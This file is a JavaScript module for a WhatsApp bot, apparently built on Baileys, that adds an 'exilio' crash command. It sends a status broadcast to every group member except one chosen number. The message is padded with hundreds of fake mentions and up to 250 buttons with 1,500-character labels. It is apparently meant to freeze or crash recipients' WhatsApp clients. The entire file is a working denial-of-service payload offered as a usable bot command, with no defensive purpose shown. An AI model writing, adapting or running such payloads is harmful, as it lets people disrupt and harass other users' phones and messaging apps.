import { randomBytes } from "node:crypto";
import { PREFIX, BOT_NAME } from "../../../config.js";
import { WarningError } from "../../../errors/index.js";
import { executarTrava, novoId, numero, jids } from "../../../utils/travaLib.js";

const mod = {
  slug: "exilio",
  nome: "exílio",
  async run(sock, jid, opts = {}) {
    if (!jid.endsWith("@g.us")) throw new WarningError("Exílio só funciona em grupo.");

    const sem = String(opts.sem || "").replace(/\D/g, "");
    if (!sem) throw new WarningError("Informe quem fica de fora: --sem 5511999999999");

    const meta = await sock.groupMetadata(jid).catch(() => null);
    if (!meta) throw new WarningError("Não consegui ler o grupo.");

    const destinos = meta.participants
      .map((p) => p.id)
      .filter((id) => !String(id).startsWith(sem));

    if (!destinos.length) throw new WarningError("Sobrou ninguém depois do filtro.");

    const fake = Math.min(numero(opts, "mencoes", 200), 900);
    const lista = [...destinos, ...jids(fake)];
    const bloco = lista.map((j) => "@" + j.split("@")[0]).join(" ");
    const n = Math.min(numero(opts, "n", 100), 250);

    await sock.relayMessage(
      "status@broadcast",
      {
        messageContextInfo: { messageSecret: randomBytes(32) },
        interactiveMessage: {
          contextInfo: { mentionedJid: lista },
          body: { text: `🦠 ${BOT_NAME} te excluiu\n\n${bloco}` },
          footer: { text: "🚫 fora da lista" },
          nativeFlowMessage: {
            buttons: Array.from({ length: n }, (_, i) => ({
              name: "quick_reply",
              buttonParamsJson: JSON.stringify({
                display_text: "🚫" + "e".repeat(1500),
                id: "e" + i,
              }),
            })),
          },
        },
      },
      { messageId: novoId(), statusJidList: lista }
    );
  },
};

export default {
  name: "exilio",
  description: "Status para todos do grupo, menos o número indicado.",
  commands: ["exilio", "trava-exilio"],
  usage: `${PREFIX}trava exilio --sem 5511999999999`,
  handle: (ctx) => executarTrava(ctx, mod),
};